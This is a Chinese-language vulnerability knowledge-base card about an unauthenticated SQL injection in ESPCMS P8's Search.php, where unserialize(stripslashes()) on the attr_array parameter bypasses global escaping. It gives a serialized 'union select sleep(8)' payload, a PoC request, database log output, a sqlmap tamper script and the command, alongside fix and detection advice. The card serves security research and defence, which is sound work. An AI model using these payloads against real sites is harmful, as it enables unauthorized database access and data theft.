---
id: web-generic-sqli-espcms-search-attr-array-unserialize-stripslashes
title: ESPCMS P8 Search.php 的 unserialize(stripslashes($_GET[attr_array])) 绕过全局 addslashes：反序列化出的数组键直接拼入 attrname/b.$key，未授权 SQL 注入（时间盲注）
type: scenario
domain: web
path: web/generic/sqli
technique: espcms-attr-array-unserialize-stripslashes-sqli
tags:
- php
- sqli
- espcms
- cms
- unserialize
- stripslashes
- addslashes
- filter-bypass
- time-blind
- union
- code-audit
- mysql
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1353
  verified_at: '2026-12-17T09:49:07+08:00'
  notes: 已对照原文全文与img/01-10逐图核对：全局过滤 espcms_magic_quotes()/stripslashes_deep、Search.php 的 unserialize(stripslashes(\$_GET['attr_array'])) 漏洞行、var_dump 三行输出、foreach 中 attrname='\$key' 与 b.\$key='\$value'/FIND_IN_SET 拼接、Postman 请求与 sqlmap 输出（MySQL >= 5.0.0、Apache 2.4.23/PHP 5.5.38）、tamper 脚本、管理员驳回截图均与原文/图片一致。修正：img/07 的 MySQL 日志截图只出现 attrname='1' union select sleep(8)-- -' 这一条注入语句，同次请求的 SELECT COUNT(*) ... espcms_document AS a LEFT JOIN ... AS b 语句未含 b.1' 注入片段（故原文并未『看到两条注入语句』），已把卡中该表述改为原样日志，并将 b.1' union... 注明为按代码推导的 Sink2 形态；另注明原文称第51行、截图行号为53。affected_versions 未设正确（原文未给受影响版本区间，仅测试包 ESPCMS_P8_18101601_INSTALL）；无CVE。dedup 重跑仅命中自身+4 related（不同产品/不同 sink），其余new；路径 web/generic/sqli 合法、domain==path 首段；正文无来源URL/作者名/文章ID/比赛名。
url: /docs/web/generic/sqli/web-generic-sqli-espcms-search-attr-array-unserialize-stripslashes/
draft: false
kb_aliases:
- ESPCMS SQL 注入
- ESPCMS P8 Search.php 注入
- attr_array unserialize 注入
- stripslashes unserialize 绕过全局过滤
- espcms_magic_quotes 绕过
- ESPCMS attr_array 注入
- phpserialize tamper
---

## 一句话结论

ESPCMS P8 的 `Search.php` 第 51 行处（截图中行号为 53）`$_REQUEST['attr_array'] = unserialize(stripslashes($_GET['attr_array']));`：全局 `espcms_magic_quotes()` 刚对 `$_GET` 做了 `add_magic_quotes`（`'` → `\'`），这里却从原始 `$_GET['attr_array']` 取串、先 `stripslashes` 把反斜杠删掉、再 `unserialize` 出攻击者可控的 key/value 数组，并在全局过滤**之后**把它赋回 `$_REQUEST['attr_array']`；随后的 foreach 把数组的 `$key` 直接拼进 `attrname='$key'` 与 `b.$key='$value'`（`$value` 为数组时拼 `FIND_IN_SET('$where_val', b.$key)`），造成未授权 SQL 注入（原文用 `union select sleep(8)` 在 MySQL 日志中验证，sqlmap 配合 phpserialize tamper 可跑出注入点）。

## 原理

- **全局过滤**（`espcms_magic_quotes()`）：`get_magic_quotes_gpc()` 为真时先 `stripslashes_deep` 掉 `$_GET/$_POST/$_COOKIE`；随后对 `$_GET/$_POST/$_COOKIE/$_SERVER` 执行 `add_magic_quotes`（给引号加反斜杠），并 `$_REQUEST = array_merge($_GET, $_POST)`。正常使用 `$_REQUEST['attr_array']` 时单引号会被转义成 `\'`。
- **漏洞行**：`$_REQUEST['attr_array'] = unserialize(stripslashes($_GET['attr_array']));`（`install_pack/espcms_web/Search.php`，原文称第 51 行处，截图中行号为 53）。
  - 直接读原始 `$_GET['attr_array']`，`stripslashes` 正好把全局 `add_magic_quotes` 刚加上的 `\` 删掉；
  - 再 `unserialize` 得到 PHP 数组（攻击者用 `a:1:{s:<len>:"<payload>";i:1;}` 让 `$key` = payload、`$value` = 1）；
  - 赋值发生在全局过滤之后，覆盖掉 `$_REQUEST['attr_array']` 中本来已被转义的那份。
- **Sink 1（先触发）**：foreach 中 `$db_att_where = " AND isclass=1 AND attrname='$key'"; $countnum = espcms_db_num($db_table_model_att, $db_att_where);` → 实际 SQL：`SELECT COUNT(*) AS num FROM espcms_document_model_att WHERE 1=1 AND isclass=1 AND attrname='1' union select sleep(8)-- -'`。
- **Sink 2**：`$countnum > 0` 时（`$value=1` 不是数组 → else 分支）`$db_where .= " AND b.$key='$value'";`（按代码推导，走到该分支时 SQL 会形如 `... AND b.1' union select sleep(8)-- -='1'`）；`$value` 为数组时 `$db_where_or .= " FIND_IN_SET('$where_val',b.$key)"`（`$key`、`$where_val` 同样未过滤）。
- 前置条件：`$_REQUEST['keyword']` 必须非空，否则 `ESPCMS_Dialog::Message_Page('db_err')` 直接结束（原文 POST `keyword=a&mid=0`）。
- 原文用 MySQL general log 看到注入后的 `attrname='1' union select sleep(8)-- -'` 语句（同次请求随后的 `SELECT COUNT(*) ... espcms_document AS a LEFT JOIN ... AS b` 语句在日志截图中未出现 `b.1'` 注入片段，即该次 `$countnum` 未大于 0、未走 Sink 2 的 else 分支），说明 `stripslashes + unserialize` 的数组键绕过了整站转义。

## 触发条件

- ESPCMS P8 代码（原文测试包为 ESPCMS_P8_18101601_INSTALL，`install_pack/espcms_web/Search.php`；原文未给出受影响版本区间）。
- 入口 `index.php?ac=Search&at=List`，`attr_array` 参数可由攻击者控制（GET）。
- `keyword` 非空（`$_REQUEST['keyword']`，可 POST 传 `keyword=a`）。
- 全局过滤为 `espcms_magic_quotes()` 的 `add_magic_quotes` 模式（该代码路径对 `$_REQUEST['attr_array']` 的覆盖发生在过滤之后）。

## 利用步骤

1. 构造 PHP 序列化数组作为 `attr_array`：`a:1:{s:28:"1' union select sleep(8)-- -";i:1;}`（键为 payload、值为 `1`）。
2. 请求 `index.php?ac=Search&at=List&attr_array=<上述序列化串>`，POST `keyword=a&mid=0`。
3. 服务端 `unserialize(stripslashes(...))` 得到 `["1' union select sleep(8)-- -" => 1]`，foreach 拼出 `attrname='1' union select sleep(8)-- -'` 并执行 `espcms_db_num`，`sleep(8)` 生效。
4. 批量利用：写 sqlmap tamper（把 payload 包成 `{payload: 1}` 后 `phpserialize.dumps`），`--data="keyword=a&mid=0" --tamper=serialize.py -p attr_array` 跑注入点。

## PoC

```text
GET /ESPCMS_P8_18101601_INSTALL/install_pack/index.php?ac=Search&at=List&attr_array=a:1:{s:28:%221%27%20union%20select%20sleep(8)--%20-%22;i:1;}
POST: keyword=a&mid=0
```

MySQL 日志（原文截图）：

```sql
SELECT COUNT(*) AS num FROM espcms_document_model_att WHERE 1=1 AND isclass=1 AND attrname='1' union select sleep(8)-- -'
SELECT COUNT(*) AS num FROM espcms_document AS a LEFT JOIN espcms_document_attr AS b ON a.did=b.did WHERE 1=1 AND a.isclass=1 AND a.isbase=0 AND a.lng='cn' AND a.title LIKE '%a%'
```

sqlmap tamper（原文）：

```python
import phpserialize
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL

def dependencies():
    pass

def tamper(payload, **kwargs):
    retVal = payload
    if payload:
        payload = {payload: 1}
        retVal = phpserialize.dumps(payload)
    return retVal
```

```bash
python sqlmap.py -u "http://127.0.0.1/safe/ESPCMS_P8_18101601_INSTALL/install_pack/index.php?ac=Search&at=List&attr_array=" \
  --data="keyword=a&mid=0" --tamper=serialize.py --level 3 --dbms=mysql 5.5 --method="GET" -p attr_array
```

## 变体与关联

- 同机制（全局 addslashes 被 `stripslashes` 抵消）的已有卡：[[web-generic-sqli-stripslashes-cancel-addslashes]]、[[web-generic-sqli-mkcms-ucenter-stripslashes-active-reg]]；本条的差异点在于 `stripslashes` 之后还有 `unserialize` → 数组键/值在过滤之后被赋回 `$_REQUEST`，并把数组键当作列名/属性名拼进 SQL。
- unserialize 类参数绕过全局过滤另见：[[web-generic-sqli-iconv-utf8-to-gbk-wide-byte-unserialize-bypass]]（base64+unserialize）。
- `attr_array` 数组拼 where 的另一例：[[web-generic-sqli-niushop-getgoodsbylistconditions-attr-array-where-string]]。
- 模式：任何「过滤后代码又 `stripslashes`/`urldecode`/`base64_decode`/`unserialize` 一次」的链路都会让全局转义失效；`$key` 这种「数组键当标识符」（`b.$key`、`attrname='$key'`）的拼接比字符串值更隐蔽。

## 检测与防御

- **修复**：不要对来自 `$_GET/$_POST` 的已转义参数再做 `stripslashes`；不可信输入杜绝 `unserialize`（或至少 `['allowed_classes' => false]` 且不直接进入 SQL）；SQL 值用预处理/参数化查询，`$key` 这类列名/属性名用白名单校验。
- **加固**：`espcms_magic_quotes` 之后不要再把 `$_REQUEST` 覆盖为未过滤的数据；把 `attr_array` 从数组反序列化改为 `json_decode` 后按白名单字段取值。
- **检测**：对 `attr_array` 等参数中出现 `a:`/`O:`/`s:` 序列化前缀、`union select`、`sleep(`、`--` 的请求告警；数据库日志中 `attrname='` 后出现 `union`/`sleep` 的语句。
